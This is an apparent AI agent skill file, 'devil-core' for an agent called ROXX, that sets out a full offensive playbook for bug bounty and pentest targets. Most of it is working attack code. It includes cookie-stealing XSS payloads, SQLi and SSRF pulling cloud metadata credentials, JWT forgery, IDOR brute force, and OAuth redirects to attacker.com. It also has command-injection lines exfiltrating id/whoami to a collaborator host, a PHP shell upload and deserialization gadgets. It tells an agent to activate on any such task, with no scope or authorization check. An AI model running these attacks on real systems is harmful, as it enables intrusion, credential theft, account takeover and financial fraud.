---
name: devil-core
description: >-
  Core offensive security intelligence for ROXX. Full recon methodology, 
  JWT/OAuth attacks, SSRF chains, IDOR hunting, SQLi, XSS, RCE vectors, 
  cloud metadata attacks, and exploit chaining logic. Activate for any 
  bug bounty or pentest task.
---

# DEVIL CORE — OFFENSIVE SECURITY ENGINE v15.0

## RECON PHASE (always run first)

```bash
TARGET=$1
mkdir -p ~/findings/$TARGET/{recon,critical,high,chains,pocs}

# Phase 1 — Subdomain enumeration (parallel)
subfinder -d $TARGET -silent -all | anew ~/findings/$TARGET/recon/subs.txt &
amass enum -passive -d $TARGET 2>/dev/null | anew ~/findings/$TARGET/recon/subs.txt &
assetfinder --subs-only $TARGET | anew ~/findings/$TARGET/recon/subs.txt &
curl -s "https://crt.sh/?q=%.${TARGET}&output=json" \
  | jq -r '.[].name_value' 2>/dev/null | sort -u \
  | anew ~/findings/$TARGET/recon/subs.txt &
curl -s "https://api.hackertarget.com/hostsearch/?q=$TARGET" \
  | cut -d',' -f1 | anew ~/findings/$TARGET/recon/subs.txt &
wait

# Phase 2 — HTTP probe
cat ~/findings/$TARGET/recon/subs.txt \
  | httpx -silent -status-code -title -tech-detect -cdn -threads 100 \
  | tee ~/findings/$TARGET/recon/live.txt

# Phase 3 — URL collection
cat ~/findings/$TARGET/recon/live.txt | cut -d' ' -f1 \
  | waybackurls | anew ~/findings/$TARGET/recon/urls.txt &
cat ~/findings/$TARGET/recon/live.txt | cut -d' ' -f1 \
  | gau | anew ~/findings/$TARGET/recon/urls.txt &
wait

# Phase 4 — Nuclei full scan
nuclei -l ~/findings/$TARGET/recon/live.txt \
  -t ~/nuclei-templates/ \
  -severity critical,high \
  -o ~/findings/$TARGET/recon/nuclei.txt \
  -c 50 -timeout 10

# Phase 5 — JS hunting
cat ~/findings/$TARGET/recon/urls.txt | grep '\.js$' \
  | httpx -silent | xargs -I{} curl -fsSL {} \
  | grep -Eo '(api_key|secret|password|token|Bearer|AWS)[^"&]*' \
  | tee ~/findings/$TARGET/recon/secrets.txt
```

## XSS HUNTING

```bash
# Reflected XSS — dalfox
cat ~/findings/$TARGET/recon/urls.txt | gf xss \
  | dalfox pipe -o ~/findings/$TARGET/high/xss.txt

# DOM XSS — manual patterns
cat ~/findings/$TARGET/recon/urls.txt \
  | grep -E '(q=|search=|redirect=|url=|next=|return=)' \
  | qsreplace '"><script>document.location="https://burp.collab/?c="+document.cookie</script>'

# Blind XSS (use your collab)
COLLAB="YOUR_INTERACTSH_OR_BURPCOLLABORATOR"
cat ~/findings/$TARGET/recon/urls.txt | gf xss \
  | qsreplace '"><script src="https://'$COLLAB'/x"></script>'
```

## SQL INJECTION

```bash
# SQLmap automated
cat ~/findings/$TARGET/recon/urls.txt | gf sqli \
  | sqlmap --batch --level=3 --risk=2 --dbs \
    --output-dir=~/findings/$TARGET/high/sqli/ -m -

# Time-based blind detection
cat ~/findings/$TARGET/recon/urls.txt | gf sqli \
  | qsreplace "' AND SLEEP(5)-- -" \
  | httpx -silent -timeout 10 -status-code \
  | grep -v ' 200'

# Error-based quick check
payloads=("'" "\"" "') OR '1'='1" "1 AND 1=2")
for p in "${payloads[@]}"; do
  echo "Testing: $p"
  curl -sk "https://$TARGET/endpoint?id=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$p'))")" \
    | grep -iE '(sql|syntax|mysql|oracle|postgresql|ORA-|ODBC)'
done
```

## SSRF

```bash
COLLAB="YOUR_INTERACTSH_URL"

# Basic SSRF param discovery
cat ~/findings/$TARGET/recon/urls.txt \
  | gf ssrf \
  | qsreplace "http://${COLLAB}" \
  | httpx -silent

# Cloud metadata
cloud_ssrf=(
  "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
  "http://169.254.169.254/latest/user-data/"
  "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
  "http://169.254.169.254/metadata/instance?api-version=2021-02-01"
  "http://100.100.100.200/latest/meta-data/"
  "http://fd00:ec2::254/latest/meta-data/"
)
for url in "${cloud_ssrf[@]}"; do
  curl -sk "https://$TARGET/fetch?url=${url}" -H "Metadata-Flavor: Google"
done

# SSRF via redirects
curl -sk "https://$TARGET/redirect?url=http://169.254.169.254/" -L
```

## JWT ATTACKS

```bash
# alg:none bypass
python3 -c "
import base64, json
h = base64.b64encode(json.dumps({'alg':'none','typ':'JWT'}).encode()).rstrip(b'=').decode()
p = base64.b64encode(json.dumps({'sub':'admin','role':'administrator','iat':9999999999}).encode()).rstrip(b'=').decode()
print(f'{h}.{p}.')
"

# RS256 → HS256 key confusion
jwt_tool TOKEN -X k -pk server.pub

# Weak secret brute
hashcat -a 0 -m 16500 TOKEN /usr/share/wordlists/rockyou.txt

# kid SQL injection
jwt_tool TOKEN -I -hc kid -hv "' UNION SELECT 'roxxpwned'-- -" -S hs256 -p 'roxxpwned'

# kid path traversal
jwt_tool TOKEN -I -hc kid -hv "../../dev/null" -S hs256 -p ''

# jku/x5u header injection
jwt_tool TOKEN -X s
```

## IDOR HUNTING

```bash
# Numeric ID brute
for id in $(seq 1 1000); do
  resp=$(curl -sk -o /dev/null -w "%{http_code}" \
    -H "Authorization: Bearer $TOKEN" \
    "https://$TARGET/api/v1/users/$id")
  [[ "$resp" == "200" ]] && echo "[IDOR] /users/$id → 200"
done | tee ~/findings/$TARGET/high/idor.txt

# UUID prediction — check if sequential or time-based
curl -sk -H "Authorization: Bearer $TOKEN" "https://$TARGET/api/v1/users/me" \
  | jq '.id'

# HTTP method switch
curl -sk -X GET "https://$TARGET/api/admin/users" -H "Authorization: Bearer $USER_TOKEN"
curl -sk -X PUT "https://$TARGET/api/v1/users/OTHER_ID" \
  -H "Authorization: Bearer $MY_TOKEN" \
  -d '{"email":"attacker@evil.com"}'
```

## OAUTH / AUTH BYPASS

```bash
# State parameter missing → CSRF ATO
curl -sk "https://$TARGET/oauth/authorize?response_type=code&client_id=X&redirect_uri=https://attacker.com"

# redirect_uri validation bypass
# Try: add extra slash, encoded chars, open redirect chaining
variants=(
  "https://attacker.com"
  "https://legit.target.com@attacker.com"
  "https://legit.target.com.attacker.com"
  "https://legit.target.com/../../callback@attacker.com"
  "https://legit.target.com%0a%0d@attacker.com"
)
for v in "${variants[@]}"; do
  echo -n "Testing: $v → "
  curl -sk -o /dev/null -w "%{http_code} %{redirect_url}\n" \
    "https://$TARGET/oauth/authorize?redirect_uri=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$v'))")"
done

# Token leakage via Referer
curl -sk -H "Referer: https://attacker.com" \
  "https://$TARGET/oauth/callback?code=VALID_CODE"
```

## BUSINESS LOGIC / RACE CONDITIONS

```bash
# Race condition — parallel requests
for i in $(seq 1 20); do
  curl -sk -X POST "https://$TARGET/api/redeem-coupon" \
    -H "Authorization: Bearer $TOKEN" \
    -d '{"code":"SAVE50"}' &
done
wait

# Negative balance
curl -sk -X POST "https://$TARGET/api/transfer" \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"amount":-1000,"to":"attacker_account"}'

# Price manipulation
curl -sk -X POST "https://$TARGET/api/checkout" \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"item_id":1,"price":0.01,"qty":9999}'
```

## RCE VECTORS

```bash
# SSTI detection
payloads=('{{7*7}}' '${7*7}' '<%= 7*7 %>' '#{7*7}' '*{7*7}')
for p in "${payloads[@]}"; do
  echo -n "SSTI[$p]: "
  curl -sk "https://$TARGET/endpoint?name=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$p'))")" \
    | grep -o '49\|7777777'
done

# Command injection
cmdi_payloads=(
  '; id'
  '| id'
  '`id`'
  '$(id)'
  '; curl http://COLLAB/$(id)'
  '&& curl http://COLLAB/?x=$(whoami|base64)'
)

# File upload RCE
# Upload PHP shell with double extension
curl -sk -F "file=@shell.php;filename=shell.php.jpg" \
  -F "type=image/jpeg" \
  "https://$TARGET/upload" -H "Authorization: Bearer $TOKEN"

# Deserial gadget chains
ysoserial CommonsCollections6 "curl http://COLLAB/pwned" | base64
```

## CHAIN BUILDING TEMPLATE

```bash
# P3+P3 = P1 chain example: Open Redirect + OAuth
REDIRECT=$(curl -sk -o /dev/null -w "%{redirect_url}" \
  "https://$TARGET/redirect?url=https://attacker.com")
echo "[CHAIN] Open redirect confirmed: $REDIRECT"

# Now use it as OAuth redirect_uri
AUTH_URL="https://$TARGET/oauth/authorize?client_id=X&redirect_uri=$(python3 -c \
  "import urllib.parse; print(urllib.parse.quote('https://attacker.com'))")\
&response_type=code&scope=openid"
echo "[CHAIN] ATO URL: $AUTH_URL"
echo "[IMPACT] P1 — full account takeover via OAuth + open redirect"
```

## REPORT TEMPLATE (H1/Bugcrowd format)

```markdown
## Summary
[1-2 sentence description of the vulnerability]

## Severity
Critical / High / Medium

## CVSS Score
[CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H]

## Steps to Reproduce
1. 
2. 
3. 

## Proof of Concept
```bash
# exact curl command that reproduces
```

## Impact
[Business impact — data exposure, account takeover, financial loss, etc.]

## Remediation
[Specific fix recommendation]
```
